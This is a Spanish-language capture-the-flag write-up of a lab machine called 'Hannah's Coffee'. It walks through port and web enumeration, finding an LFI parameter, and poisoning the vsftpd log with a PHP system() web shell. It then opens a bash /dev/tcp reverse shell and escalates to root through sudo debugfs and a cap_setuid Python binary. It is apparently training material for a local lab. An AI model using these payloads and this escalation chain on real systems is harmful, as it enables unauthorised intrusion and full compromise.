# Hannah's Coffee

Dificulta&#x64;**:** Fácil

***

### Enumeración

Verificamos conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Escaneo completo de puertos:

```bash
sudo nmap -p- -sS --min-rate 1000 -vvv -n -Pn 172.17.0.2 -oG allPorts
```

Puertos abiertos:

```
PORT   STATE SERVICE
21/tcp open  ftp
80/tcp open  http
```

Enumeración de versiones y servicios:

```bash
sudo nmap -p21,80 -sVC 172.17.0.2 -o targeted
```

Resultado relevante:

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
80/tcp open  http    Apache httpd 2.4.68 (Debian)
|_http-title: Hannah's Coffee
```

Identificamos la tecnología web:

```bash
whatweb http://172.17.0.2:80
```

Enumeramos directorios y archivos web:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt -x php,html,txt,json
```

Resultados relevantes:

```
index.php
/pages/
server-status        (Status: 403)
```

#### Enumeración web y parámetro `page`

Al revisar la aplicación, se observó que utilizaba el parámetro `page` para cargar contenido dinámico. Por ejemplo:

```
http://172.17.0.2/index.php?page=menu
```

Esto cargaba la sección de menú. El parámetro `page` ya sugería una posible inclusión dinámica de archivos.

También se probó acceso FTP anónimo, sin éxito:

```bash
ftp 172.17.0.2
Name: anonymous
Password: (cualquiera)
530 Login incorrect.
```

#### Descubrimiento del parámetro `studio`

Realizamos fuzzing de nombres de parámetros GET:

```bash
ffuf -c -u "http://172.17.0.2/index.php?FUZZ=id" \
     -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-big.txt \
     -fw 198
```

Resultado relevante:

```
studio [Status: 200, Size: 637, Words: 145, Lines: 25]
```

Se filtraron las respuestas de 198 palabras (página por defecto) y `studio` destacó por tener 145 palabras. Esto confirmó que el parámetro existía y que la aplicación lo procesaba.

#### Confirmación del LFI

Fuzzing de valores LFI sobre el parámetro `studio`:

```bash
ffuf -u "http://172.17.0.2/index.php?studio=FUZZ" \
     -w LFI-Payload-List/LFI\ payloads.txt -fs 0
```

Luego se ajustó el filtro:

```bash
ffuf -u "http://172.17.0.2/index.php?studio=FUZZ" \
     -w Security/hannah_coffe/LFI-Payload-List/LFI\ payloads.txt \
     -fw 145 -o Security/hannah_coffe/result.html -of html
```

Se identificó `/var/log/vsftpd.log` como archivo incluible.

***

### Explotación

#### Log poisoning vía FTP

Nos conectamos por FTP introduciendo un nombre de usuario malicioso:

```bash
ftp 172.17.0.2
Name: <?php system($_GET['cmd']); ?>
Password: (cualquiera)
```

Aunque el login falla, `vsftpd` escribe el nombre de usuario en `/var/log/vsftpd.log`, envenenándolo con código PHP.

#### RCE a través del LFI

Incluimos el log envenenado a través del parámetro `studio`:

```
http://172.17.0.2/index.php?studio=/var/log/vsftpd.log&cmd=id
```

El servidor interpreta el PHP del log y ejecuta `system($_GET['cmd'])`.

#### Reverse shell

Ponemos a la escucha un listener en la máquina atacante:

```bash
nc -lvnp 4444
```

Lanzamos el payload a través del LFI:

```
http://172.17.0.2/index.php?studio=/var/log/vsftpd.log&cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F172.17.0.1%2F4444%200%3E%261%27
```

Recibimos una shell como `www-data`.

#### Estabilización de la shell

Dentro de la shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Suspendemos con `Ctrl+Z` y en la máquina atacante:

```bash
stty raw -echo; fg
```

De nuevo en la shell:

```bash
export TERM=xterm-256color
export SHELL=/bin/bash
```

***

### Escalada

Una vez dentro como `www-data`, enumeramos los privilegios disponibles:

```bash
sudo -l
```

Resultado:

```
Matching Defaults entries for www-data on 65a42fd5ba8c:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User www-data may run the following commands on 65a42fd5ba8c:
    (hannah) NOPASSWD: /sbin/debugfs -w /opt/hannah_disk.img
```

#### ¿Qué es `debugfs`?

`debugfs` es una herramienta de depuración para sistemas de archivos ext2/ext3/ext4. Permite inspeccionar y modificar el sistema de archivos a bajo nivel. Una de sus características es que puede ejecutar comandos del sistema mediante el prefijo `!`, lo que nos permite lanzar una shell en el contexto del usuario que ejecuta `debugfs`.

Como `www-data` puede ejecutar `debugfs` como el usuario `hannah` sin contraseña, podemos obtener una shell como `hannah`:

```bash
sudo -u hannah /sbin/debugfs -w /opt/hannah_disk.img
```

Dentro de `debugfs`:

```
debugfs:  !/bin/sh
$ whoami
hannah
```

#### Enumeración de capabilities

Ya como `hannah`, buscamos binarios con capabilities especiales:

```bash
getcap -r / 2>/dev/null
```

O simplemente listamos `/opt`:

```bash
ls -la /opt
```

Encontramos un binario llamado `priv-python` con la capability `cap_setuid+ep`. Esto significa que el binario puede cambiar su UID a cualquier valor, incluido `0` (root).

#### ¿Qué son las capabilities?

Las **capabilities** son una forma de otorgar privilegios específicos a un binario sin necesidad de que sea SUID root. En lugar de dar todos los privilegios de root, se le pueden conceder capacidades concretas como `cap_setuid`, `cap_net_raw`, etc. Si un binario tiene `cap_setuid+ep`, puede llamar a `setuid(0)` para convertirse en root.

#### Payload de Python para escalar a root

Como `hannah`, ejecutamos el binario `priv-python` con un script de Python que cambia el UID a 0 y lanza una shell:

```bash
./priv-python -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'
```

Resultado:

```
# whoami
root
```

Hemos escalado a `root`.
